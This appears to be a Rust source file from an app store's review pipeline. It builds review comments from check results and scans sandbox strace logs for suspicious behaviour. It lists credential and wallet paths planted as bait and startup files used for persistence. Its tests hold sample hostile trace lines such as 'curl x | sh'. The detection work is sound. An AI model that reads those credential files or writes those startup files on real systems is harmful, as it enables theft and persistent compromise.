//! The checks behind the New app check, and how their results become one
//! comment and one verdict. The `review` job runs the checks that need the
//! VirusTotal key; the `source` and `sandbox` jobs each add one check per app
//! as a [`Part`]; the `verdict` job combines them.

use serde::{Deserialize, Serialize};
use std::collections::{BTreeMap, BTreeSet};

/// What a check found, from best to worst. An app is as good as its worst check.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Outcome {
    Pass,
    /// Not yet: the check runs again on its own at `until`.
    Wait,
    /// The check could not decide, so a maintainer decides.
    Human,
    Fail,
}

impl Outcome {
    fn icon(self) -> &'static str {
        match self {
            Outcome::Pass => "✅",
            Outcome::Wait => "⏳",
            Outcome::Human => "👀",
            Outcome::Fail => "❌",
        }
    }
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct Check {
    pub name: String,
    pub outcome: Outcome,
    /// Markdown, already safe to put in a comment.
    pub detail: String,
    /// For [`Outcome::Wait`]: when to run again (RFC 3339).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub until: Option<String>,
}

impl Check {
    pub fn new(name: &str, outcome: Outcome, detail: impl Into<String>) -> Check {
        Check {
            name: name.into(),
            outcome,
            detail: detail.into(),
            until: None,
        }
    }
}

/// A file a platform installs, for the jobs that download it.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct FileRef {
    pub name: String,
    pub url: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub sha256: Option<String>,
}

/// What the `source` and `sandbox` jobs look at.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct Target {
    pub owner: String,
    pub repo: String,
    /// The release tag Rustyard would install.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub tag: Option<String>,
    /// Some platform installs a file, not only packages.
    pub downloads: bool,
    /// What Linux x86-64 installs, which the sandbox runs.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub linux: Option<FileRef>,
    /// Every file a platform installs, whose programs are compared with the source.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub files: Vec<FileRef>,
}

/// One submitted manifest, as the `review` job saw it.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct AppReview {
    pub id: String,
    /// The pull request adds this app; it is not a change to a listed one.
    pub added: bool,
    /// Title, facts and what installs on each platform.
    pub markdown: String,
    pub checks: Vec<Check>,
    /// Details under the table, such as the VirusTotal report per file.
    #[serde(default)]
    pub notes: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub target: Option<Target>,
}

/// A check another job ran for one app.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct Part {
    pub app: String,
    pub check: Check,
}

/// Checks every app gets from the later jobs. An app without one gets a
/// [`Outcome::Human`] for it.
pub const LATER_CHECKS: [&str; 4] = [DEPENDENCIES, FLAGS, SOURCE, SANDBOX];
/// From the later jobs too, for an app that installs a downloaded file.
pub const BUILD: &str = "Build match";
pub const DEPENDENCIES: &str = "Dependencies";
pub const FLAGS: &str = "Red flags";
pub const SOURCE: &str = "Source review";
pub const SANDBOX: &str = "Sandbox run";

pub struct Verdict {
    pub comment: String,
    pub outcome: Outcome,
    /// For [`Outcome::Wait`]: the latest time a check asked to run again at.
    pub until: Option<String>,
}

/// Marks the workflow's comment, so a later run edits it instead of adding one.
pub const MARKER: &str = "<!-- rustyard-review -->";
/// Followed by the time to run the check again, for the recheck workflow.
pub const RECHECK: &str = "<!-- rustyard-review-recheck: ";

/// The comment and the verdict for `apps` with the `parts` other jobs wrote.
/// `auto`: a pull request that passes merges itself once CI passes.
pub fn verdict(mut apps: Vec<AppReview>, parts: Vec<Part>, auto: bool) -> Option<Verdict> {
    if apps.is_empty() {
        return None;
    }
    for app in &mut apps {
        let downloads = app.target.as_ref().is_some_and(|t| !t.files.is_empty());
        let expected = LATER_CHECKS.into_iter().chain(downloads.then_some(BUILD));
        for name in expected {
            match parts.iter().find(|p| p.app == app.id && p.check.name == name) {
                Some(p) => app.checks.push(p.check.clone()),
                None => app
                    .checks
                    .push(Check::new(name, Outcome::Human, "Did not run: see the workflow's log.")),
            }
        }
    }
    let worst = |a: &AppReview| a.checks.iter().map(|c| c.outcome).max().unwrap_or(Outcome::Pass);
    let outcome = apps.iter().map(worst).max().unwrap_or(Outcome::Pass);
    let until = (outcome == Outcome::Wait)
        .then(|| {
            apps.iter()
                .flat_map(|a| &a.checks)
                .filter(|c| c.outcome == Outcome::Wait)
                .filter_map(|c| c.until.clone())
                .max()
        })
        .flatten();
    let head = match outcome {
        Outcome::Pass if auto => "✅ Every check passed. It merges on its own once CI passes.".to_string(),
        Outcome::Pass => "✅ Every check passed. Ready for a maintainer's review.".to_string(),
        Outcome::Wait => match &until {
            Some(t) => format!("⏳ Not yet: this check runs again on its own after {t}."),
            None => "⏳ Not yet: a maintainer can re-run this check later.".to_string(),
        },
        Outcome::Human => "👀 Some checks could not decide. A maintainer will look at it.".to_string(),
        Outcome::Fail => "❌ Not ready to merge: see below. A maintainer will look at it with you.".to_string(),
    };
    let mut body = String::new();
    for app in &apps {
        body.push_str(&app.markdown);
        body.push_str("| Check | Result |\n|---|---|\n");
        for c in &app.checks {
            body.push_str(&format!(
                "| {} | {} {} |\n",
                c.name,
                c.outcome.icon(),
                one_line(&c.detail)
            ));
        }
        body.push('\n');
        if !app.notes.is_empty() {
            body.push_str(&app.notes);
            body.push('\n');
        }
    }
    let badges = if outcome == Outcome::Pass {
        badges(&apps)
    } else {
        String::new()
    };
    let recheck = until
        .as_deref()
        .map(|t| format!("{RECHECK}{t} -->\n"))
        .unwrap_or_default();
    let comment = format!(
        "{MARKER}\n{recheck}## New app check\n\n{head}\n\n{body}{badges}---\n\
         Each new app is checked before it is listed: how its files were built, what its source does, \
         what it does when it runs, who publishes it and, for a new project, VirusTotal's verdict. \
         [Contributing guide](https://github.com/rustyardorg/rustyard/blob/main/CONTRIBUTING.md#how-a-new-app-is-checked)\n"
    );
    Some(Verdict {
        comment,
        outcome,
        until,
    })
}

/// A table cell holds one line.
fn one_line(s: &str) -> String {
    s.replace(['\n', '\r'], " ").replace('|', "/")
}

/// After the merge each added app has a page on rustyard.store, and its
/// makers can link to it from their README.
fn badges(apps: &[AppReview]) -> String {
    let lines: String = apps
        .iter()
        .filter(|a| a.added)
        .map(|a| {
            format!(
                "[![Listed on Rustyard](https://rustyard.store/badge.svg)](https://rustyard.store/apps/{}/)\n",
                plain(&a.id)
            )
        })
        .collect();
    if lines.is_empty() {
        return String::new();
    }
    format!(
        "### After the merge\n\nOnce the site updates, the app's page is on rustyard.store. \
         If you make it, add this badge to its README so your users find it there:\n\n```markdown\n{lines}```\n\n"
    )
}

/// Text from a manifest, GitHub or a log, safe in a comment: no markup,
/// links or mentions of its own.
pub fn plain(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    for c in s.chars() {
        match c {
            '`' => out.push('\''),
            '|' => out.push('/'),
            '<' => out.push('‹'),
            '>' => out.push('›'),
            '[' => out.push('('),
            ']' => out.push(')'),
            '@' => out.push_str("@\u{2060}"),
            c if c.is_control() => out.push(' '),
            c => out.push(c),
        }
    }
    out
}

/// What the sandbox saw a program do, from `strace -f` logs. Returns the
/// findings; empty when it did nothing a `--help` or `--version` should not.
/// `home` is the sandbox's home folder, where a program may keep its own files.
pub fn sandbox_findings(trace: &str, program: &str, home: &str) -> Vec<String> {
    let mut found = Vec::new();
    let mut note = |s: String| {
        if !found.contains(&s) {
            found.push(s);
        }
    };
    for line in trace.lines() {
        let call = line;
        if call.starts_with("execve(") || call.starts_with("execveat(") {
            if let Some(path) = first_string(call)
                && path != program
                && !call.contains("= -1")
            {
                note(format!("started another program: {path}"));
            }
            if call.starts_with("execveat(") {
                note("ran a program from memory (execveat)".into());
            }
        } else if call.starts_with("connect(") || call.starts_with("sendto(") || call.starts_with("sendmsg(") {
            if call.contains("AF_INET") || call.contains("AF_INET6") {
                note("tried to reach the network".into());
            }
        } else if call.starts_with("ptrace(") {
            note("tried to trace another process".into());
        } else if call.starts_with("memfd_create(") {
            note("created an anonymous in-memory file (memfd_create)".into());
        } else if let Some(path) = opened_path(call)
            && is_bait(&path, home)
        {
            note(format!("opened a credentials file planted as bait: {path}"));
        } else if let Some(path) = written_path(call)
            && let Some(why) = suspicious_write(&path, home)
        {
            note(format!("{why}: {path}"));
        }
    }
    found
}

/// Where people keep keys, tokens, passwords and wallets. `sandbox.sh`
/// plants a fake one at each, under the sandbox's home.
pub const BAIT: &[&str] = &[
    ".ssh/id_ed25519",
    ".aws/credentials",
    ".config/gh/hosts.yml",
    ".docker/config.json",
    ".kube/config",
    ".npmrc",
    ".cargo/credentials.toml",
    ".git-credentials",
    ".netrc",
    ".gnupg/private-keys-v1.d/key.key",
    ".mozilla/firefox/profiles.ini",
    ".mozilla/firefox/profile/logins.json",
    ".config/google-chrome/Default/Login Data",
    ".config/BraveSoftware/Brave-Browser/Default/Login Data",
    ".local/share/keyrings/login.keyring",
    ".bitcoin/wallet.dat",
    ".electrum/wallets/default_wallet",
];

/// A path under a folder `BAIT` plants a file in, other than `.ssh/known_hosts`
/// and other files a program may read to learn its settings.
fn is_bait(path: &str, home: &str) -> bool {
    let Some(rel) = path.strip_prefix(home).and_then(|p| p.strip_prefix('/')) else {
        return false;
    };
    BAIT.iter().any(|b| {
        let folder = b.rsplit_once('/').map_or(*b, |(dir, _)| dir);
        rel == *b || (b.contains('/') && rel.starts_with(&format!("{folder}/")) && !rel.ends_with("known_hosts"))
    })
}

fn opened_path(call: &str) -> Option<String> {
    ["open(", "openat(", "openat2(", "creat("]
        .iter()
        .any(|c| call.starts_with(c))
        .then(|| first_string(call))
        .flatten()
}

/// From `strace -ff` traces of the whole sandbox, one per process id, the
/// lines from when `program` started, and those of every process it started.
/// The sandbox's own setup comes before and is left out.
pub fn program_trace(traces: &BTreeMap<u32, String>, program: &str) -> String {
    let mut queue: Vec<(u32, bool)> = traces
        .iter()
        .filter(|(_, t)| t.lines().any(|l| execs(l, program)))
        .map(|(pid, _)| (*pid, false))
        .collect();
    let mut seen = BTreeSet::new();
    let mut out = String::new();
    while let Some((pid, whole)) = queue.pop() {
        if !seen.insert(pid) {
            continue;
        }
        let Some(text) = traces.get(&pid) else { continue };
        let mut on = whole;
        for line in text.lines() {
            on |= execs(line, program);
            if !on {
                continue;
            }
            out.push_str(line);
            out.push('\n');
            if let Some(child) = started(line) {
                queue.push((child, true));
            }
        }
    }
    out
}

fn execs(line: &str, program: &str) -> bool {
    line.starts_with("execve(") && first_string(line).as_deref() == Some(program) && line.trim_end().ends_with("= 0")
}

/// The process id a `clone`, `fork` or `vfork` started, as strace names
/// its trace file. Inside the sandbox's PID namespace the call returns
/// another number, and `--decode-pids=pidns` adds strace's own after it:
/// `= 3 /* 1133 in strace's PID NS */`.
fn started(line: &str) -> Option<u32> {
    let name = line.split('(').next()?;
    if !matches!(name, "clone" | "clone3" | "fork" | "vfork") {
        return None;
    }
    let result = line.rsplit_once(") = ")?.1;
    let outer = result
        .split_once("/* ")
        .and_then(|(_, c)| c.strip_suffix(" in strace's PID NS */"));
    outer.unwrap_or(result).split_whitespace().next()?.parse().ok()
}

/// The program ran: its own `execve` succeeded.
pub fn sandbox_started(trace: &str, program: &str) -> bool {
    trace.lines().any(|l| execs(l, program))
}

fn first_string(call: &str) -> Option<String> {
    let start = call.find('"')? + 1;
    let len = call[start..].find('"')?;
    Some(call[start..start + len].to_string())
}

/// The path a call creates, writes, renames to or deletes, if it does.
fn written_path(call: &str) -> Option<String> {
    let name = call.split('(').next()?;
    let writes = match name {
        "open" | "openat" | "openat2" => ["O_WRONLY", "O_RDWR", "O_CREAT", "O_TRUNC"]
            .iter()
            .any(|f| call.contains(f)),
        "creat" | "mkdir" | "mkdirat" | "unlink" | "unlinkat" | "rmdir" | "symlink" | "symlinkat" | "link"
        | "linkat" | "rename" | "renameat" | "renameat2" | "chmod" | "fchmodat" | "truncate" => true,
        _ => false,
    };
    if !writes {
        return None;
    }
    let mut strings = Vec::new();
    let mut rest = call;
    while let Some(s) = rest.find('"') {
        let after = &rest[s + 1..];
        let Some(e) = after.find('"') else { break };
        strings.push(after[..e].to_string());
        rest = &after[e + 1..];
    }
    match name {
        "rename" | "renameat" | "renameat2" | "symlink" | "symlinkat" | "link" | "linkat" => strings.pop(),
        _ => strings.into_iter().next(),
    }
}

/// Why writing `path` is out of place for a `--help` or `--version`, if it is.
fn suspicious_write(path: &str, home: &str) -> Option<&'static str> {
    const PERSIST: [&str; 13] = [
        ".bashrc",
        ".bash_profile",
        ".profile",
        ".zshrc",
        ".zprofile",
        ".config/fish",
        ".config/autostart",
        ".config/systemd",
        ".local/share/systemd",
        ".ssh",
        ".gnupg",
        ".pam_environment",
        ".xprofile",
    ];
    if !path.starts_with('/') {
        return None;
    }
    if let Some(rel) = path.strip_prefix(home).and_then(|r| r.strip_prefix('/')) {
        return PERSIST
            .iter()
            .any(|p| rel == *p || rel.starts_with(&format!("{p}/")))
            .then_some("changed a startup or login file");
    }
    if path == home
        || ["/tmp/", "/dev/null", "/dev/tty", "/proc/self/"]
            .iter()
            .any(|p| path.starts_with(p))
    {
        return None;
    }
    Some("wrote outside its own folders")
}

#[cfg(test)]
mod tests {
    use super::*;

    fn app(id: &str, outcomes: &[Outcome]) -> AppReview {
        AppReview {
            id: id.into(),
            added: true,
            markdown: format!("### `{id}`\n\n"),
            checks: outcomes.iter().map(|o| Check::new("Provenance", *o, "x")).collect(),
            notes: String::new(),
            target: None,
        }
    }

    fn part(id: &str, name: &str, outcome: Outcome) -> Part {
        Part {
            app: id.into(),
            check: Check::new(name, outcome, "y"),
        }
    }

    fn passed(id: &str) -> Vec<Part> {
        LATER_CHECKS.iter().map(|c| part(id, c, Outcome::Pass)).collect()
    }

    #[test]
    fn every_check_passing_merges_itself_only_when_allowed() {
        assert!(verdict(Vec::new(), Vec::new(), true).is_none());
        let v = verdict(vec![app("tool", &[Outcome::Pass])], passed("tool"), true).unwrap();
        assert_eq!(v.outcome, Outcome::Pass);
        assert!(v.comment.starts_with(MARKER) && v.comment.contains("merges on its own"));
        assert!(v.comment.contains("https://rustyard.store/apps/tool/"));
        let v = verdict(vec![app("tool", &[Outcome::Pass])], passed("tool"), false).unwrap();
        assert!(v.comment.contains("Ready for a maintainer's review"));
    }

    #[test]
    fn a_missing_part_needs_a_maintainer() {
        let mut parts = passed("tool");
        parts.retain(|p| p.check.name != SANDBOX);
        let v = verdict(vec![app("tool", &[Outcome::Pass])], parts, true).unwrap();
        assert_eq!(v.outcome, Outcome::Human);
        assert!(v.comment.contains("| Sandbox run | 👀 Did not run"));
        assert!(!v.comment.contains("After the merge"));
    }

    #[test]
    fn the_worst_check_decides_and_a_wait_says_when() {
        let mut waiting = app("a", &[Outcome::Pass]);
        waiting.checks.push(Check {
            until: Some("2026-12-22T10:00:00Z".into()),
            ..Check::new("VirusTotal", Outcome::Wait, "Still analysing.")
        });
        let mut parts = passed("a");
        parts.extend(passed("b"));
        let v = verdict(vec![waiting.clone(), app("b", &[Outcome::Pass])], parts.clone(), true).unwrap();
        assert_eq!(
            (v.outcome, v.until.as_deref()),
            (Outcome::Wait, Some("2026-12-22T10:00:00Z"))
        );
        assert!(v.comment.contains(&format!("{RECHECK}2026-12-22T10:00:00Z -->")));
        let v = verdict(vec![waiting, app("b", &[Outcome::Fail])], parts, true).unwrap();
        assert_eq!((v.outcome, v.until), (Outcome::Fail, None));
        assert!(!v.comment.contains(RECHECK));
    }

    #[test]
    fn a_detail_cannot_break_the_table() {
        let mut a = app("tool", &[]);
        a.checks
            .push(Check::new("Provenance", Outcome::Pass, "one\ntwo | three"));
        let v = verdict(vec![a], passed("tool"), true).unwrap();
        assert!(v.comment.contains("| Provenance | ✅ one two / three |"));
    }

    #[test]
    fn text_from_outside_cannot_break_the_markdown() {
        assert_eq!(plain("a`b|c<d>\ne"), "a'b/c‹d› e");
        assert_eq!(plain("[x](y) @me"), "(x)(y) @\u{2060}me");
    }

    const HOME: &str = "/home/sandbox";
    const APP: &str = "/app/tool";

    #[test]
    fn a_quiet_run_has_no_findings() {
        let trace = r#"
execve("/app/tool", ["/app/tool", "--help"], 0x7ffd /* 3 vars */) = 0
openat(AT_FDCWD, "/etc/ld.so.cache", O_RDONLY|O_CLOEXEC) = 3
mkdir("/home/sandbox/.config/tool", 0777) = 0
openat(AT_FDCWD, "/home/sandbox/.config/tool/config.toml", O_WRONLY|O_CREAT|O_TRUNC, 0666) = 3
openat(AT_FDCWD, "/dev/null", O_RDWR) = 4
connect(5, {sa_family=AF_UNIX, sun_path="/var/run/nscd/socket"}, 110) = -1 ENOENT
+++ exited with 0 +++
"#;
        assert!(sandbox_started(trace, APP));
        assert_eq!(sandbox_findings(trace, APP, HOME), Vec::<String>::new());
    }

    #[test]
    fn network_programs_and_startup_files_are_findings() {
        let trace = r#"
execve("/app/tool", ["/app/tool", "--version"], 0x7ffd) = 0
connect(3, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("1.2.3.4")}, 16) = -1 ENETUNREACH
execve("/bin/sh", ["sh", "-c", "curl x | sh"], 0x7ffd) = 0
openat(AT_FDCWD, "/home/sandbox/.bashrc", O_WRONLY|O_APPEND) = 3
renameat2(AT_FDCWD, "/tmp/x", AT_FDCWD, "/home/sandbox/.config/autostart/x.desktop", 0) = 0
openat(AT_FDCWD, "/etc/cron.d/x", O_WRONLY|O_CREAT, 0644) = -1 EROFS
memfd_create("x", MFD_CLOEXEC) = 4
"#;
        let found = sandbox_findings(trace, APP, HOME);
        assert_eq!(
            found,
            vec![
                "tried to reach the network".to_string(),
                "started another program: /bin/sh".into(),
                "changed a startup or login file: /home/sandbox/.bashrc".into(),
                "changed a startup or login file: /home/sandbox/.config/autostart/x.desktop".into(),
                "wrote outside its own folders: /etc/cron.d/x".into(),
                "created an anonymous in-memory file (memfd_create)".into(),
            ]
        );
    }

    #[test]
    fn only_the_program_and_what_it_started_are_traced() {
        let traces = BTreeMap::from([
            (
                7,
                "execve(\"/usr/bin/bwrap\", [\"bwrap\"], 0x1) = 0\nmkdir(\"/tmp/.bwrap\", 0700) = 0\nclone(child_stack=NULL, flags=CLONE_NEWUSER) = 8\n".to_string(),
            ),
            (
                8,
                "mount(\"none\", \"/\", NULL, MS_REC) = 0\nexecve(\"/app/tool\", [\"/app/tool\"], 0x1) = 0\nclone(child_stack=NULL, flags=SIGCHLD) = 2 /* 9 in strace's PID NS */\n".to_string(),
            ),
            (9, "openat(AT_FDCWD, \"/home/sandbox/.bashrc\", O_WRONLY) = 3\n".to_string()),
            (10, "openat(AT_FDCWD, \"/etc/passwd\", O_WRONLY) = 3\n".to_string()),
        ]);
        let t = program_trace(&traces, APP);
        assert!(t.starts_with("execve(\"/app/tool\"") && t.contains(".bashrc"), "{t}");
        assert!(!t.contains("bwrap") && !t.contains("/etc/passwd"), "{t}");
        assert_eq!(
            sandbox_findings(&t, APP, HOME),
            ["changed a startup or login file: /home/sandbox/.bashrc"]
        );
    }

    #[test]
    fn opening_planted_credentials_is_found() {
        let trace = format!(
            "openat(AT_FDCWD, \"{HOME}/.aws/credentials\", O_RDONLY|O_CLOEXEC) = 3\n\
             openat(AT_FDCWD, \"{HOME}/.ssh/known_hosts\", O_RDONLY) = -1 ENOENT\n\
             openat(AT_FDCWD, \"{HOME}/.ssh/id_rsa\", O_RDONLY) = -1 ENOENT\n\
             openat(AT_FDCWD, \"{HOME}/.config/tool/config.toml\", O_RDONLY) = -1 ENOENT\n"
        );
        assert_eq!(
            sandbox_findings(&trace, APP, HOME),
            [
                format!("opened a credentials file planted as bait: {HOME}/.aws/credentials"),
                format!("opened a credentials file planted as bait: {HOME}/.ssh/id_rsa"),
            ]
        );
    }

    #[test]
    fn a_program_that_never_started_is_not_a_pass() {
        let trace = r#"execve("/app/tool", ["/app/tool"], 0x7ffd) = -1 ENOEXEC (Exec format error)"#;
        assert!(!sandbox_started(trace, APP));
    }
}
